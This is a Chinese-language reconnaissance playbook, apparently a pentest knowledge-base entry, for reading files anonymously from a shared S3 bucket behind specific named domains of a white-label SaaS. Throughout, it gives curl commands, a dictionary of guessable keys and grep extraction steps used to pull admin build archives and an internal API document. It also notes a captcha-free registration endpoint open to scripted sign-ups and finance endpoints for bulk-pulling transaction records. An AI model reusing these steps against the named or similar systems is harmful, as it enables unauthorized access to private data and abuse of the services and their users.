# S3 共享 commonOss 桶：ListBucket 关闭 + 已知 Key 匿名直读

## 0. 前置与定位

- 目标形态：多租户白标 SaaS（Cocos/Vue 大厅 + 独立 siteadmin 后台 + `<siteCode>` 租户号），公共静态资源与后台构建包混放同一个 S3 兼容桶。
- 桶名/域名的两个来源：
  - `/cocos/config_data.json`（前端硬编码 AES 密钥解密）里的 `commonOssBucket` 与 `commonOssDomain` 两个字段；
  - 任意静态资源 URL 的主机名首段：`<bucket>.<static-domain>`。
- 关键认知差异（与「ListBucket 开放」的桶不同）：
  - 本类桶 `?list-type=2` 返回 **403 AccessDenied**，`GET /` 也是 403 —— 桶策略禁列举；
  - 但对象本身按 ACL/前缀部分公开，**已知 Key 直接 GET 得 200**。
  - 所以「不可列举」≠「不可读」。枚举手段失效时，靠 key 字典 + 泄漏的路径继续推进。
- 已验证实例（同一桶，两个租户入口互证）：
  - 共享桶：`https://sweykpro.pubs3static.com`，别名域 `https://<cdn-alias>.c1oudfront.com`（CloudFront 指向同一 ap-east-1 桶）；
  - 入口 A：`https://jxyl2.vip`（task#34 / finding 126）；
  - 入口 B：`https://8cc131.com`（task#36 / finding 136，siteCode=2288）；
  - 租户自有桶 `op71jf-2288-ppp.s3.ap-east-1.amazonaws.com` 同名 key 全部 403，仅 `index.html` / `robots.txt` / `cocos/config_data.json` / `assets/` 前缀可读 —— 泄漏面在**共享桶**，不在租户桶（见 §4.2）。

## 1. 双别名同源验证（必做，决定后面能用几个域）

```bash
# 同一对象在两个候选静态域上取 md5
for h in <host-a> <host-b>; do
  printf '%s ' "$h"; curl -s "https://$h/apidoc/tasko.html" | md5sum
done
```

判据：md5 与 content-length 完全一致 → 两个域名是**同一个桶**的两个匿名别名（本例 `ba224b121203512f5711a35e521b095e` / 89132B）。用途：
- 一个域被 WAF/限速封掉时换另一个域；
- 反证「某对象的 403」是对象级策略而非域名级封锁。

## 2. 主判据：ListBucket 403 + 已知 Key 200

```bash
B=https://<bucket-host>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36'

# 阴性：桶不可列举
curl -s -o /dev/null -w 'list=%{http_code}\n' "$B/?list-type=2"                       # 403
curl -s -o /dev/null -w 'root=%{http_code}\n' "$B/"                                    # 403

# 阳性：已知 key 直读
curl -s -A "$UA" -o tasko.html -w '%{http_code} %{size_download}\n' "$B/apidoc/tasko.html"
grep -o '<title>[^<]*' tasko.html                                                      # <title>TASKO
```

判据三连：`?list-type=2` 403 → 已知 key 200 → **不存在 key 返回 403 AccessDenied（本桶实测；部分桶为 404 NoSuchKey）**。三条齐才排除 CDN/SPA 兜底页：兜底页对任意路径都返回 200 HTML，绝不会给出 S3 XML 错误体。

```bash
curl -s "http://<bucket-host>/zz-nonexist-9137.txt"   # 403 + <Error><Code>AccessDenied</Code>（263B XML）
```

## 3. 已知 Key 字典（按命中优先排序）

```
apidoc/tasko.html                       # YApi 导出的接口文档（本次主证据）
apidoc/<其它>.html
siteadmin/apisite/siteadmin.zip         # 后台站点管理包 → template/*.xlsx 导入模板
siteadmin/119.zip                       # 发行/图标资源包（内含 cocos.zip）
siteadmin/PlatFormDiagram.zip           # 架构图 png
siteadmin/COCOS.zip                     # 大厅资源
siteadmin/active_config.rar             # 后台配置（本例 403，保留作阴性对照）
authCode/<site>/<rand>.json             # 站点授权码（msg/code/data，data 为密文）
```

key 名的三路来源：① 前端 bundle 里硬编码的资源路径；② 同一 SaaS 其他站点的公开页/错误页里出现的 zip 名；③ 固定业务文件名（导入模板、架构图、导出报表命名规律 `siteadmin/apisite/<type>Export-<id>.zip`）。

## 4. 产物利用

```bash
unzip -l siteadmin.zip
# → siteadmin/template/otherBlackBoxTemplate.xlsx   11798 B  后台「黑名单导入」模板
unzip -l 119.zip
# → cocos.zip → cocos/icon/37/*.png                48332 B
curl -s -o pd.zip "$B/siteadmin/PlatFormDiagram.zip" && unzip -l pd.zip     # 2 png, 67347 B
```

价值点：
- **Excel 模板的列名 = 后台字段名**，直接反推后台表单/数据库列（黑名单导入 → 风控模块存在且可写）；
- 架构图与发行包确认后端模块划分与租户号规律，为后台入口凭据强度验证/接口探测提供路径与参数；
- 文档类对象（`apidoc/*.html`）常是 YApi/Apifox 导出页，含完整接口契约。

### 4.1 本次 apidoc 落地内容（可直接复用的情报形态）

`apidoc/tasko.html`（89KB，标题 TASKO，YApi 导出）列出 12 个 POST 接口：

```
/api/foreign/openApi/proxy/user/register
/api/foreign/openApi/proxy/user/validateToken
/api/foreign/openApi/proxy/user/refreshToken
/api/foreign/openApi/proxy/site/finance/deposits
/api/foreign/openApi/proxy/site/finance/withdrawals
/api/foreign/openApi/proxy/user/finance/amount/query
/api/foreign/openApi/proxy/user/finance/amount/exchange
/api/foreign/openApi/proxy/site/finance/amount/exchangeOrderCheck
/api/foreign/openApi/proxy/site/game/listSearchGamePage
/api/foreign/openApi/proxy/site/game/getGamePlatformList
/api/foreign/openApi/proxy/user/game/apiLogout
/api/foreign/openApi/proxy/site/statistics/daily
```

`register` 入参只有 `userId/nickName/avatar/phone/email/userType/loginId/currency/registerIP`，**无验证码/滑块字段** —— 说明该通道在设计上不校验人机，只要网关挂载即可脚本注册并拿到 token（本次在业务网关未挂载，统一返回 `41000`，需换 foreign/partner 网关域）。
`site/finance/deposits`、`site/finance/withdrawals` 的 `pageSize` 最大 1000 —— 一旦拿到 partner 凭据即为交易记录批量拉取接口。提取方式：

```bash
grep -oE '/api/[a-zA-Z0-9_/{}-]+' tasko.html | sort -u
sed -n 's/.*Path：\(.*\)/\1/p' tasko.html | head
```

### 4.2 租户自有桶对照（防误判，也是阴性情报）

```bash
TB=https://<tenant-bucket>-<siteCode>-ppp.s3.ap-east-1.amazonaws.com
curl -s -o /dev/null -w '%{http_code}\n' "$TB/apidoc/tasko.html"      # 403
curl -s -o /dev/null -w '%{http_code}\n' "$TB/siteadmin/119.zip"      # 403
curl -s -o idx.html -w '%{http_code} %{size_download}\n' "$TB/index.html"   # 200，md5 与大厅首页一致
```

结论口径：`config_data.json` 里的 `ossBucket`（租户桶）通常只放 `/cocos/config_data.json`、`/assets/`、`index.html`、`robots.txt`；**后台构建包和 apidoc 在共享 `commonOssBucket` 里**。所以拿到配置后两个桶都要试，但不要因为租户桶 403 就否掉结论。

## 5. 阴性对照（防夸大，必写进报告）

```bash
curl -s -o /dev/null -w '%{http_code}\n' "$B/siteadmin/active_config.rar"   # 403 AccessDenied
curl -s -o /dev/null -w '%{http_code}\n' "$B/siteadmin/COCOS.zip"           # 403（本例）
curl -s -o /dev/null -w '%{http_code}\n' -X PUT --data "probe" "$B/zz-probe.txt"  # 403
curl -s -o /dev/null -w '%{http_code}\n' "$B/zz-nonexist-9137.txt"          # 403 AccessDenied（本桶；非 NoSuchKey）
```

结论口径：**桶不是全桶开放，而是桶策略 + 对象 ACL 部分公开**；影响面是「可读已公开对象」，不是「可列举可写」。

## 6. 失败/坑对照表

| 现象 | 原因 | 处置 |
|---|---|---|
| `?list-type=2` 403 | 桶策略禁列举（本类常态） | 走已知 key 直读，别停手 |
| 已知 key 也 403 | 该对象未开放（如 active_config.rar、COCOS.zip） | 只记 403，换 key 继续 |
| 403 body 含 `NoSuchBucket` | 桶名/域映射错 | 换 `<bucket>.s3.<region>.amazonaws.com` 或其它 CDN 别名域 |
| 随机 key 返回 403 `AccessDenied`（不是 `NoSuchKey`） | 桶策略对未命中对象也拒绝，**或**前面有统一拦截 | 只要有任一已知 key 200 就能定性；全 403 时换别名域/换 `s3.<region>` 直连 |
| 200 但 body 是 HTML 首页 | CDN/SPA 兜底页假阳性 | 用不存在键对照：必须拿到 S3 XML 错误体才算真桶 |
| 只测一个域就下结论 | 别名域策略可能不同 | 至少两域 md5 比对同源 |
| 体积/状态码异常 | 走了 mitm 代理 | `curl --noproxy '*'` |

## 7. 延展

1. `siteadmin/*.zip` 的模板/导出件 → 后台字段字典 → 后台登录与导入接口的访问控制验证/参数面；
2. `apidoc/*.html` 里的无验证码 `register` → 脚本注册接口防护验证 + token 复用（换 foreign/partner 网关域重试）；
3. 与同域族的 ListBucket 开放桶条目（`whitelabel-saas-oss-devtest-bucket-anon-list-tenant-siteadmi`）区分：那条是**可列举**桶，本条是**不可列举但已知 key 可读**，两条互为补充的桶暴露判定面；
4. 本桶同一份对象被两个不同租户站点（jxyl2.vip / 8cc131.com）引用 —— 一个 entry 泄露可横向复用到全部分站，报告时按「共享面」定级而非单站。